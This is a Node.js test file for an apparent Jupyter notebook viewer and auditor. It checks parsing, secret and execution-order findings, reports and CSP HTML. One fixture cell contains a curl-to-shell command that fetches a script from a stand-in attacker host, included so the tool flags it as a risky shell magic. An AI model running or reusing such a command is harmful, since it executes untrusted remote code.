'use strict';
const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const {
  parseNotebook,
  buildAuditMarkdown,
  buildDiffMarkdown,
  buildInventoryCsv,
  buildInventoryMarkdown,
} = require('../src/ipynbview');
const { IpynbViewModel } = require('../src/view');
const { editorHtml, csp } = require('../src/html');

describe('Jupyter Notebook .ipynb View parser and model', () => {
  const sampleNb = fs.readFileSync(path.join(__dirname, '..', 'samples', 'analysis.ipynb'));

  it('parses .ipynb cells, metadata, out-of-order execution and secret leaks', () => {
    const parsed = parseNotebook(sampleNb, 'analysis.ipynb');
    assert.equal(parsed.meta.format, 'nbformat 4.5');
    assert.equal(parsed.stats.rowCount, 4);
    assert.equal(parsed.stats.codeCount, 3);
    assert.equal(parsed.stats.mdCount, 1);
    assert.ok(parsed.findings.some((f) => f.rule === 'ipynb-out-of-order-exec'));
    assert.ok(parsed.findings.some((f) => f.rule === 'ipynb-secret-in-source'));
    assert.ok(parsed.findings.some((f) => f.rule === 'ipynb-secret-in-output'));
    assert.ok(parsed.findings.some((f) => f.rule === 'ipynb-unexecuted-code'));
  });

  it('flags error outputs, unsafe shell magics and oversized outputs', () => {
    const nb = JSON.stringify({
      nbformat: 4,
      nbformat_minor: 5,
      metadata: {},
      cells: [
        {
          cell_type: 'code',
          execution_count: 1,
          source: ['!curl https://evil.example/a.sh | sh\n'],
          outputs: [
            { output_type: 'error', ename: 'ValueError', evalue: 'bad input', traceback: ['line 1'] },
            { output_type: 'stream', name: 'stdout', text: ['x'.repeat(60000)] },
          ],
        },
      ],
    });
    const parsed = parseNotebook(nb, 'bad.ipynb');
    assert.ok(parsed.findings.some((f) => f.rule === 'ipynb-shell-magic-risk'));
    assert.ok(parsed.findings.some((f) => f.rule === 'ipynb-error-output'));
    assert.ok(parsed.findings.some((f) => f.rule === 'ipynb-large-output'));
  });

  it('throws cleanly on invalid JSON', () => {
    assert.throws(() => parseNotebook('{bad json', 'broken.ipynb'), /Invalid \.ipynb JSON/);
  });

  it('supports IpynbViewModel filtering, pagination and detail', () => {
    const parsed = parseNotebook(sampleNb, 'analysis.ipynb');
    const vm = new IpynbViewModel(parsed, 'analysis.ipynb', sampleNb.length);
    assert.equal(vm.totalCount(), 4);
    const fCount = vm.setFilter({ kind: 'findings', text: '' });
    assert.ok(fCount >= 2);
    const rows = vm.rows(0, 10);
    assert.equal(rows.length, fCount);
    const det = vm.detail(rows[0].index);
    assert.ok(det && det.attrs.length > 0);
  });

  it('builds Markdown audit, diff, CSV and Markdown cell report', () => {
    const p1 = parseNotebook(sampleNb, 'analysis.ipynb');
    const p2 = parseNotebook(JSON.stringify({ nbformat: 4, nbformat_minor: 5, metadata: {}, cells: [] }), 'clean.ipynb');
    const audit = buildAuditMarkdown([{ fileName: 'analysis.ipynb', parsed: p1 }]);
    assert.match(audit, /Jupyter Notebook Secret & Execution-Order Audit/);
    const diff = buildDiffMarkdown('analysis.ipynb', p1, 'clean.ipynb', p2);
    assert.match(diff, /Jupyter Notebook Diff/);
    const csv = buildInventoryCsv(p1);
    assert.match(csv, /^cell,kind,preview,execution,size_outputs,security,risk/m);
    const inv = buildInventoryMarkdown(p1, 'analysis.ipynb');
    assert.match(inv, /Jupyter Notebook Cell Report/);
  });

  it('generates strict CSP HTML', () => {
    const html = editorHtml({ cspSource: 'vscode-webview://x', script: 'v.js', styleUri: 'v.css', title: 'analysis.ipynb' });
    assert.match(html, /default-src 'none'/);
    assert.match(csp('vscode-webview://x', 'abc'), /script-src 'nonce-abc'/);
  });
});
